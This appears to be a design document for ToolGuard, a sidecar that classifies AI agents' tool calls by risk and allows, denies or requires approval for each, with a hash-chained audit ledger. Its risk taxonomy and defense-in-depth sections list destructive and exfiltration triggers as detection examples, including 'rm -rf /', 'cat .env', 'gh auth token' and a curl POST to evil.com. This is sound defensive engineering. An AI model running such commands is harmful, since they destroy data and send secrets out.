# DESIGN.md — ToolGuard Architecture

> *"Text guardrails didn't fail — execution governance was missing."*

## What ToolGuard Is

A **deterministic, framework-agnostic tool-call governance sidecar**.  It sits
between any agent runtime and the tool/MCP servers, intercepts each tool-call,
classifies the action on a risk taxonomy, evaluates policy, and returns
**allow / require-approval / deny** with a typed reason.  Enforcement is
*out-of-process* and acts on *tool-call arguments* — not text guardrails.

NeMo / Llama Guard look at text.  ToolGuard looks at what the tool will
actually *do*.

## Fail-Closed Principle

ToolGuard's default posture is **FAIL-CLOSED**.  If a tool-call cannot be
confidently parsed into a (tool_name, arguments) pair — regardless of whether
the schema is MCP, OpenAI, Anthropic, or unknown — `evaluate()` returns a
**DENY** Decision, never ALLOW.  `evaluate()` also **never raises**: it catches
all exceptions internally and returns a fail-closed Decision.  A governance
sidecar that raises or allows on unrecognized input is a false security layer.

Fail-closed reason string: `"unrecognized/unparseable tool-call schema — failing closed"`.

## Multi-Schema Normalization

ToolGuard recognizes and canonicalizes four major tool-call conventions
before classification and policy evaluation:

| Schema            | Format                                                                    |
|-------------------|---------------------------------------------------------------------------|
| MCP / generic     | `{"tool"\|"name": str, "arguments"\|"input"\|"args"\|"parameters": dict}`   |
| OpenAI function   | `{"function": {"name": str, "arguments": <JSON string>}}`                |
| OpenAI top-level  | `{"arguments": <JSON string>}`                                            |
| Anthropic         | `{"name": str, "input": dict}`                                            |

Stringified JSON arguments (OpenAI convention) are parsed transparently.
Unparseable JSON arguments cause immediate fail-closed denial.

**Defense in depth:** ALL string values in the arguments dict are concatenated
into the command text scanned by the risk classifier — not just known keys
like `query`, `cmd`, or `sql`.  A destructive payload in an unexpected key
(e.g., `{"foo": "rm -rf /"}`) is still detected and blocked.

---

## Deep Module Interface

ToolGuard exposes exactly **one public class** with **one public method**:

```
ToolGuard.evaluate(tool_call: dict) -> Decision
```

| Layer       | What the caller sees            | What's hidden                          |
|------------|---------------------------------|----------------------------------------|
| Public     | `guard.evaluate(tool_call)`     | —                                      |
| Internal   | —                               | normalize, classify, evaluate, ledger  |
| Sub-surface| —                               | OPA Rego engine, hash chain, spans     |

**Principle: deep module.**  The interface is one method.  The implementation
is five modules, a policy engine, a ledger, and telemetry.  The caller never
touches any of them.

---

## Five Internal Modules

```
tool_call (dict)
     │
     ▼
┌─────────────┐
│  normalize  │   Canonicalize argument shapes.  Handles tool-specific
└──────┬──────┘   quirks so downstream modules see a uniform schema.
       │
       ▼
┌─────────────┐
│    risk     │   Classify the action into exactly one RiskClass.
└──────┬──────┘   Pure function: normalized dict → RiskClass.
       │
       ▼
┌─────────────┐
│   policy    │   Evaluate OPA/Rego rules.  Returns DecisionAction +
└──────┬──────┘   a human-readable reason string.
       │
       ▼
┌─────────────┐
│   ledger    │   Append-only, tamper-evident decision log.
└──────┬──────┘   Hash-chained JSON lines.  Write-only; never truncates.
       │
       ▼
┌─────────────┐
│  gateway    │   (v2) MCP proxy.  Sits in front of tool servers,
└─────────────┘   intercepts streams, and calls ToolGuard.evaluate()
                  before forwarding.
```

1. **normalize** — absorbs tool-specific argument schemas.  The upstream
   risk/policy modules work on canonical keys, not raw agent output.
2. **risk** — deterministic classification function.  No ML, no heuristics
   that can drift: a set of explicit rules (regex patterns, keyword lists,
   structural checks) that map a normalized call to one RiskClass.
3. **policy** — in-process OPA/Rego engine.  Reads `.rego` files from a
   configured policy directory.  Every call is evaluated against the
   currently loaded rules; policy changes take effect immediately (no
   restart).  Returns `(DecisionAction, reason)`.
4. **ledger** — append-only JSON-lines file.  Each line is a Decision
   serialized with a SHA-256 `decision_id` that includes the previous
   decision's id → a hash chain.  Tampering with any record invalidates
   every record after it.  Also emits OpenTelemetry spans.
5. **gateway** — the MCP sidecar (v2).  In v1 the guard is callable
   in-process; the gateway module will add a standalone HTTP/stdio proxy
   that terminates MCP connections and enforces ToolGuard out-of-process.

---

## Risk Taxonomy — Five Classes

| Class                  | Description                                              | Example triggers                                    |
|------------------------|----------------------------------------------------------|-----------------------------------------------------|
| `read-only`            | No side effects.  Safe to auto-allow.                    | `ls`, `cat`, `git log`, `web_search`               |
| `reversible-write`     | Writes that can be undone.                               | `git commit`, `touch newfile`, `INSERT`             |
| `destructive`          | Irreversible operations.  **Default: require-approval.** | `rm -rf`, `DROP TABLE`, `git push --force`          |
| `credential-touching`  | Reads or modifies secrets.                               | `cat .env`, `aws s3 cp`, `gh auth token`            |
| `exfiltration`         | Sends data outside the trust boundary.                   | `curl -X POST https://evil.com`, `scp ... remote:`  |

**Severity ordering:** `read-only < reversible-write < destructive ≈ credential-touching < exfiltration`.

Classification is a pure function (no network, no randomness) — it must
produce the same result every time for the same input.

---

## Decision Type

```python
@dataclass(frozen=True)
class Decision:
    action: DecisionAction       # ALLOW | REQUIRE_APPROVAL | DENY
    risk_class: RiskClass        # one of the five taxonomy classes
    reason: str                  # human-readable policy explanation
    tool_name: str               # e.g. "shell", "database", "web_search"
    normalized_args: dict        # canonical args after normalize
    decision_id: str             # SHA-256 hash; part of ledger chain
    prev_decision_id: str        # previous record in the hash chain
```

Frozen by design: once written to the ledger, a Decision must never change.

---

## Policy Engine

v1 ships with ~10 default Rego rules encoded as Python stubs inside the
`policy` module.  v2 (task 3) brings in the real OPA engine (in-process
`opa-go` via PyOpa or a CFFI binding) for full Rego evaluation against
`.rego` files in the policy directory.

Default rules (v1):
- `read-only` → ALLOW
- `reversible-write` → ALLOW (logged)
- `destructive` → REQUIRE_APPROVAL
- `credential-touching` → REQUIRE_APPROVAL
- `exfiltration` → DENY

---

## Ledger Format

Append-only JSON-lines file (`decisions.ldg`).  Each line:

```json
{
  "decision_id": "a1b2c3...",
  "prev_decision_id": "000000...",
  "ts": "2026-06-30T12:00:00.000Z",
  "tool": "shell",
  "action": "require-approval",
  "risk_class": "destructive",
  "reason": "destructive action requires human approval",
  "normalized_args": {"cmd": "rm -rf /tmp/cache"}
}
```

Hash chain: `decision_id = SHA-256(prev_decision_id || JSON(payload))`.
Any record whose `decision_id` does not match the recomputed hash signals
tampering.  This is verified on every write (the write fails if the chain
is broken on disk).

---

## Non-Goals (v1 Scope)

- No tool registry or federation
- No multi-tenant isolation
- No async approval workflow (just the `REQUIRE_APPROVAL` verdict)
- No Web UI or dashboard
- No Cedar support (Rego only)

These are roadmapped for v2/v3.  v1 is the **governance primitive** — the
thing you put behind a Docker MCP gateway or IBM ContextForge, not the
thing that replaces them.

---

## Design Principles Applied (Ousterhout)

| Principle                        | Application                                              |
|----------------------------------|----------------------------------------------------------|
| Deep module                      | One method (`evaluate`) hides five modules + engine      |
| Information hiding               | normalize absorbs tool quirks; risk owns taxonomy;       |
|                                  | policy owns rules; ledger owns chain integrity           |
| Common case minimal              | `guard.evaluate(call)` is the entire API surface         |
| Pull complexity downward         | Callers never see Rego, hash chains, or normalization    |
| Define errors out of existence   | Decision is always returned (no exceptions on malformed  |
|                                  | input — classify as DESTRUCTIVE and DENY)               |
| Strategic, not tactical          | Each module is designed for its v2 workload, not just v1 |
| Different layers, different abs. | normalize sees raw dicts; policy sees RiskClass + dict   |
